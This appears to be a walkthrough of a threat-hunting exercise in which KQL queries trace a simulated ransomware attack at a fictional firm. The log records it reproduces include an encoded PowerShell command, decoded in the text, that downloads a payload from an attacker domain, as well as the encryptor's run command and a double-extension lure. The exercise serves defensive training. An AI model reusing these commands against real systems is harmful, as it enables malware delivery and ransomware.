Some employees have said that they can't use their computers. One employee mentioned that they saw this suspicious file show up on their system.

![alt text](image.png)

---

**Q: 1. What is the filename of this note?**

```kql
let barryUsername = Employees
| where name contains "barry shmelly"
| distinct username;
FileCreationEvents
| where username in (barryUsername) // YOU_GOT_CRYTOED_SO_GIMME_CRYPTO.txt
```

```json
{
"timestamp": "2024-02-17 04:08:45+00:00",
"hostname": "IGOY-DESKTOP",
"username": "bashmelly",
"sha256": "b5ec915c62dee70aca11d02bc9681c6d5a124158e85666e65f53375894cb0562",
"path": "C:\\\\Users\\\\Public\\\\Desktop\\\\YOU_GOT_CRYTOED_SO_GIMME_CRYPTO.txt",
"filename": "YOU_GOT_CRYTOED_SO_GIMME_CRYPTO.txt",
"process_name": "explorer.exe"
}
```

The file asks for payment and says all the files have been encrypted.

---

**Q: 2. What kind of attack is this?**

**Answer:** Ransomware

Ransomware can be very impactful and disruptive to businesses. We'll want to investigate this as quickly as possible and understand what happened.

---

**Q: 3. On how many machines was this .txt file seen?**

```kql
FileCreationEvents
| where filename contains "YOU_GOT_CRYTOED_SO_GIMME_CRYPTO.txt"
| distinct username
| count // 306
```

Wow, that's a lot of machines! Let's pick one to focus on first. It might make sense to focus on the very first victim machine.

To find the first time the file was seen, you can click on the timestamp column header and choose "Sort ascend". Or, you can add this KQL to order by timestamp:

---

**Q: 4. What time was the ransom note first seen?**

```kql
FileCreationEvents
| where filename contains "YOU_GOT_CRYTOED_SO_GIMME_CRYPTO.txt"
| order by timestamp asc
```

**Answer:** 2024-02-17 02:34:54+00:00

We'll begin our investigation by looking at the earliest machine to have been encrypted.

---

**Q: 5. What is the hostname of the system where the ransom note was first seen?**

```kql
FileCreationEvents
| where filename contains "YOU_GOT_CRYTOED_SO_GIMME_CRYPTO.txt"
| order by timestamp asc
| distinct hostname
| take 1 // UL8R-MACHINE
```

Look closer at UL8R-MACHINE around the time when the ransom note was seen (2024-02-17).

---

**Q: 6. How many files were encrypted on this machine?**

```kql
FileCreationEvents
| where hostname contains "UL8R"
| where timestamp >= datetime(2024-02-17)
| where filename contains "umadbro"
| count // 50
```

![alt text](image-1.png)

---

**Q: 7. What is the extension that was used on the encrypted files?**

**Answer:** umadbro

Well, those files can't have encrypted themselves. Let's look at the ProcessEvents logs to see if we can find any traces of that file extension on UL8R-MACHINE.

---

**Q: 8. What command was run that references the ransomware extension?**

```kql
ProcessEvents
| where hostname contains "UL8R"
```

**Answer:** "start /b C:\\\\ProgramData\\\\files_go_byebye.exe -encrypt -target C:\\\\Users\\\\ -ext .umadbro

That command mentions an executable file called files_go_byebye.exe. Now, we need to find how that file got on this machine.

---

**Q: 9. When did files_go_byebye.exe appear on this machine?**

```kql
FileCreationEvents
| where hostname contains "UL8R"
| where timestamp >= datetime(2024-02-17)
| where filename contains "files_go_byebye.exe"
```

```json
{
"timestamp": "2024-02-17 02:30:50+00:00",
"hostname": "UL8R-MACHINE",
"username": "sebone",
"sha256": "6dd9c107a0aa81529ec3283fd893a254ff7a838729f5da9cd851dcfd3b0f3496",
"path": "C:\\\\ProgramData\\\\files_go_byebye.exe",
"filename": "files_go_byebye.exe",
"process_name": "explorer.exe"
}
```

Now, let's look for suspicious activity that happened around that time on this host.

You can use this query to conduct temporal analysis on this host, where we look for activity based on timestamps.

---

**Q: 10. How many commands were run on UL8R-MACHINE during this timeframe?**

```kql
ProcessEvents
| where hostname == "UL8R-MACHINE"
| where timestamp between (datetime("2024-02-16") .. datetime("2024-02-18"))
| count //23
```

There's a base64 encoded powershell command run in this time window.

---

**Q: 11. What domain does the encoded PowerShell reference?**

```json
{
"timestamp": "2024-02-17 02:29:53+00:00",
"parent_process_name": "cmd.exe",
"parent_process_hash": "614ca7b627533e22aa3e5c3594605dc6fe6f000b0cc2b845ece47ca60673ec7f",
"process_commandline": "C:\\Windows\\System32\\powershell.exe -Nop -ExecutionPolicy bypass -enc cG93ZXJzaGVsbCAtYyAiSW52b2tlLVdlYlJlcXVlc3QgLVVyaSBodHRwOi8vbm90aWZpY2F0aW9uLWZpbmFuY2Utc2VydmljZXMuY29tL2ZpbGVzX2dvX2J5ZWJ5ZS5leGUgLU91dEZpbGUgQzpcXFByb2dyYW1EYXRhXFxmaWxlc19nb19ieWVieWUuZXhlIg==",
"process_name": "powershell.exe",
"process_hash": "6716595f0a4eeea7c0b4a34312356494c65653cfe6b4776d078bd599ca328842",
"hostname": "UL8R-MACHINE",
"username": "sebone"
}
```

**Answer:** Decoding: cG93ZXJzaGVsbCAtYyAiSW52b2tlLVdlYlJlcXVlc3QgLVVyaSBodHRwOi8vbm90aWZpY2F0aW9uLWZpbmFuY2Utc2VydmljZXMuY29tL2ZpbGVzX2dvX2J5ZWJ5ZS5leGUgLU91dEZpbGUgQzpcXFByb2dyYW1EYXRhXFxmaWxlc19nb19ieWVieWUuZXhlIg==

**Answer:** powershell -c "Invoke-WebRequest -Uri http://notification-finance-services.com/files_go_byebye.exe -OutFile C:\\ProgramData\\files_go_byebye.exe"

**Answer:** http://notification-finance-services.com

![alt text](image-2.png)

Right before the base64-encoded PowerShell is run, another strange command runs.

---

**Q: 12. What command is run right before the base64-encoded PowerShell?**

**Answer:** gpupdate /force

gpupdate /force give us a clue that the attacker might have compromised the domain controller to deploy this ransomware.

This command forces an update of Group Policy Objects (GPOs), which are tools used legitimately to control settings in a network. An attacker with elevated permissions can create a malicious GPO to deploy malware to a large number of devices.

---

**Q: 13. How many devices ran the gpupdate /force command?**

```kql
ProcessEvents
| where process_commandline contains "gpupdate /force"
| distinct username // 306
```

Before they can compromise the domain controller, the attackers must first find its location on the network. They will use Discovery techniques in order to learn more about the environment they're attacking. Attackers will often run Discovery commands when they first compromise a new machine.

One common discovery command is systeminfo, which gives an attacker information about the device they've compromised.

---

**Q: 14. How many machines at Encryptodera ran "systeminfo"?**

```kql
ProcessEvents
| where process_commandline contains "systeminfo"
| distinct username
| count // 8
```

---

**Q: 15. What was the timestamp for the first time the command was run?**

```kql
ProcessEvents
| where process_commandline contains "systeminfo" // 2024-02-02 03:32:36+00:00
```

---

**Q: 16. How many days elapsed between when the attackers ran discovery commands and when the ransomware attack started?**

**Answer:** First RansomNote seen at 2024-02-17 02:34:54+00:00 Discovery Command seen at 2024-02-02 03:32:36+00:00

**Answer:** 15

Wow, the threat actor was in the network for over two weeks before they started deploying ransomware!

Let's find out what else they did during that time.

---

**Q: 17. What is the hostname of the device on which the attackers first ran systeminfo?**

**Answer:** 41QI-LAPTOP

Let's look closer at 41QI-LAPTOP to see what else happened.

Shortly after running systeminfo, the actor used nltest /dclist to identify the company's domain controller. The domain controller is responsible for controlling authentication of users and computers in a network. The domain controller can be a valuable target for malicious actors because it can give them access to many devices and accounts in the network.

We also already know that the actor likely compromised the domain controller to push the malicious GPO.

---

**Q: 18. What was the full commandline used by the threat actor when running nltest /dclist? (paste the full commandline)**

```kql
ProcessEvents
| where hostname == "41QI-LAPTOP"
| where timestamp between (datetime(2024-02-02) ..datetime(2024-02-05))
// cmd.exe /C nltest /dclist:encryptoderafinancial.com
```

```json
{
"timestamp": "2024-02-02 03:50:36+00:00",
"parent_process_name": "cmd.exe",
"parent_process_hash": "614ca7b627533e22aa3e5c3594605dc6fe6f000b0cc2b845ece47ca60673ec7f",
"process_commandline": "cmd.exe /C nltest /dclist:encryptoderafinancial.com",
"process_name": "cmd.exe",
"process_hash": "2fe9d7608773fb0da015787d05461ea339bec5eb23314a3aff8d045debbd604e",
"hostname": "41QI-LAPTOP",
"username": "rokirby"
}
```

Your investigative partner mentions to you that they found a suspicious file on another system they were investigating. The file had a double extension- .xlsx.exe

A malicious actor might use double file extensions, like ".xlsx.exe", to trick a user into thinking they're opening a safe file, like an Excel document, when it's actually a harmful program. This technique works because some computers hide the last part of the file name, making the dangerous ".exe" part invisible.

---

**Q: 19. What is the full name of the .xlsx.exe file on 41QI-LAPTOP?**

```kql
FileCreationEvents
| where hostname == "41QI-LAPTOP"
| where filename contains ".xls"
```

```json
{
"timestamp": "2024-02-01 08:50:12+00:00",
"hostname": "41QI-LAPTOP",
"username": "rokirby",
"sha256": "96a6198c6cede66f503391040b6e41b6382d721dd108efdcb62a7a934f1bbc85",
"path": "C:\\Users\\rokirby\\Downloads\\Company_Financials_Q1_2024_Review.xlsx.exe",
"filename": "Company_Financials_Q1_2024_Review.xlsx.exe",
"process_name": "chrome.exe"
}
```

---

**Q: 20. What file shows up a few seconds after the .xlsx.exe file?**

```kql
FileCreationEvents
| where hostname == "41QI-LAPTOP"
| where timestamp between (datetime(2024-02-01 08:50:12+00:00) ..datetime(2024-02-02) )
```

**Answer:** screenconnect_client.exe

```json
{
"timestamp": "2024-02-01 08:50:23+00:00",
"hostname": "41QI-LAPTOP",
"username": "rokirby",
"sha256": "0e7e0e888f22b5cc83ce5f2560f9f331d89b8e02875e98ace822e074f2ee486b",
"path": "C:\\ProgramFiles(x86)\\ScreenConnect Client\\screenconnect_client.exe",
"filename": "screenconnect_client.exe",
"process_name": "explorer.exe"
}
```

ScreenConnect is a legitimate remote access tool. Some threat actors use remote access tools, like ScreenConnect, to establish persistence and gain remote access to a network.

---

**Q: 21. How many devices does screenconnect_client.exe appear on?**

```kql
FileCreationEvents
| where filename contains "screenconnect_client" //// 3
```

![alt text](image-3.png)

It looks like the threat actor is using double-extension files to deploy ScreenConnect on a few different devices.

Let's go back to Company_Financials_Q1_2024_Review.xlsx.exe and see if we can figure out how it was delivered to the victim.

---

**Q: 22. Check the Email logs to see if the .xlsx.exe file was sent in a link. What email address was used to send this file?**

```kql
Email
| where link contains ".xlsx"
| distinct sender //barry_shmelly@encryptoderafinancial.com"
```

Wait a second, that's the disgruntled employee we investigated earlier! Hmm.. that's strange. Let's take a closer look at all of Barry's emails.

Starting on 2024-02-01, it looks like Barry's account is used to send unusual emails.

---

**Q: 23. How many unusual emails were sent by Barry?**

```kql
Email
| where sender contains "barry_shmelly"
| where timestamp between (datetime("2024-02-01") .. datetime("2024-02-20") ) // 9
```

Taking good notes is an important part of investigating cyber intrusions. You may need to refer back to the users who received unusual emails from Barry later. Copy the recipients' email addresses and paste them somewhere safe. You can use a notepad, or add them in a comment in ADX!

To add a comment, you can add // to the start of the line, or highlight several lines and press CTRL+/ on your keyboard!

24. Type got it once you've made a note of these recipients.

recipient
rose_briggs@encryptoderafinancial.com
valerie_orozco@encryptoderafinancial.com
david_tuitt@encryptoderafinancial.com
marguerite_french@encryptoderafinancial.com
sue_brady@encryptoderafinancial.com
carl_johnston@encryptoderafinancial.com
nancy_owens@encryptoderafinancial.com
eulah_foster@encryptoderafinancial.com
robin_kirby@encryptoderafinancial.com

According to his emails, Barry quit Encryptodera on January 18th. How could he have sent these emails on February 1st? Maybe an unauthorized party gained access to Barry's account and used it to send these emails.

Let's look at Barry's AuthenticationEvents to check for anything unusual.

---

**Q: 25. What IP was used to sign into Barry's account on February 1st?**

```kql
let barryUsername = Employees
| where name contains "barry shmelly"
| distinct username;
AuthenticationEvents
| where username in (barryUsername)
| where timestamp == datetime("2024-02-01") //143.38.175.105
```

---

**Q: 26. How many other accounts did that IP log into?**

```kql
AuthenticationEvents
| where src_ip contains "143.38.175.105" // Only 1 result
```

143.38.175.105 is an external IP address. Since the attacker didn't log in to any other accounts externally, maybe they moved around within the network once they got inside. This is called lateral movement.

Let's see if we can find evidence of the threat actor moving laterally within the network.

We learned earlier that, after compromising a device, the attackers conduct discovery by running systeminfo and some other commands.

Let's take all the hosts where the threat actor ran systeminfo and look for common login patterns across those devices. You'll need to use a let statement so you can easily query data from all of these devices at once. Here's a template to help you with this:

This tells us how many different devices each IP logged into.

---

**Q: 27. How many IPs logged in to all 8 devices where the attacker ran systeminfo?**

```kql
let hosts = ProcessEvents
| where process_commandline has "systeminfo"
| distinct hostname;
AuthenticationEvents
| where hostname in (hosts)
| summarize dcount(hostname) by src_ip
| order by dcount_hostname desc //2
```

**Answer:** 10.10.0.138 8 10.10.1.104 8

There are two IPs that logged in to all 8 devices where the threat actor conducted system discovery. Both of these IPs are private IPs, that means they are internal to the network. That's a good indication that the attacker likely moved laterally within the network.

Let's just focus on one of those IPs 10.10.0.138

---

**Q: 28. What is the role of the employee who this IP address belongs to?**

```kql
Employees
| where ip_addr contains "10.10.0.138"
```

```json
{
"hire_date": "2021-05-04 00:00:00+00:00",
"name": "Lynda Smith",
"user_agent": "Mozilla/5.0 (compatible; MSIE 8.0; Windows NT 10.0; WOW64; Trident/4.0)",
"ip_addr": "10.10.0.138",
"email_addr": "lynda_smith@encryptoderafinancial.com",
"company_domain": "encryptoderafinancial.com",
"username": "lysmith",
"role": "System Administrator",
"hostname": "MEED-DESKTOP"
}
```

---

**Q: 29. How many successful logins were made from this IP?**

```kql
AuthenticationEvents
| where src_ip contains "10.10.0.138"
| where result contains "successful" //554
```

One of the hosts logged into from this IP is especially concerning. This host is a server (and it's not the mail server)!

---

**Q: 30. What is the hostname of the server the attackers logged into?**

```kql
AuthenticationEvents
| where src_ip contains "10.10.0.138"
| where result contains "successful" //554
| where hostname contains "server" // DOMAIN_CONTROLLER_SERVER
```

Oh no! The attackers logged into the domain controller 😭
